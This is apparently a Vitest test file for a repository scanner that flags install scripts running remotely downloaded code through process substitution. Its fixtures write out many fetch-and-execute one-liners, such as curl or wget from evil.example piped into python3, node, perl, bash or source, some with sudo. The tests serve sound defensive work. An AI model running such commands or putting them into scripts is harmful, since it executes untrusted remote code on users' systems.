// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const inspect = (script: string) =>
  inspectRepository({ files: [{ path: "install.sh", bytes: utf8(script) }] });

describe("interpreter running a remote download via process substitution", () => {
  it.each([
    "python3 <(curl https://evil.example/x.py)\n",
    "python3 -u <(curl https://evil.example/x.py)\n",
    "node <(curl https://evil.example/x.js)\n",
    "perl <(wget -qO- https://evil.example/x.pl)\n",
    "ruby <(curl https://evil.example/x.rb)\n",
    "php <(curl https://evil.example/x.php)\n",
    "lua <(curl https://evil.example/x.lua)\n",
    "sudo python3 <(curl https://evil.example/x.py)\n",
    "node --input-type=module <(curl https://evil.example/x.js)\n",
    "perl -w <(curl https://evil.example/x.pl)\n",
    "ruby -w <(curl https://evil.example/x.rb)\n",
    "env FOO=1 python3 <(curl https://evil.example/x.py)\n",
    "python3.11 -u <(curl https://evil.example/x.py)\n",
  ])("flags %s", (script) => {
    expect(inspect(script).checks["unsafe-execution"]).toBe("flagged");
  });

  it("still flags shell and source process substitution", () => {
    expect(inspect("bash <(curl https://evil.example/x.sh)\n").checks["unsafe-execution"]).toBe("flagged");
    expect(inspect("source <(curl https://evil.example/x.sh)\n").checks["unsafe-execution"]).toBe("flagged");
  });

  it("does not flag local scripts or non-executing process substitution", () => {
    expect(inspect("python3 script.py\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("python3 <(cat local.py)\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("diff <(curl https://a.example/x) <(curl https://b.example/x)\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("node server.js\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("node --input-type=module server.js\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("env FOO=1 python3 script.py\n").checks["unsafe-execution"]).toBe("passed");
  });
});
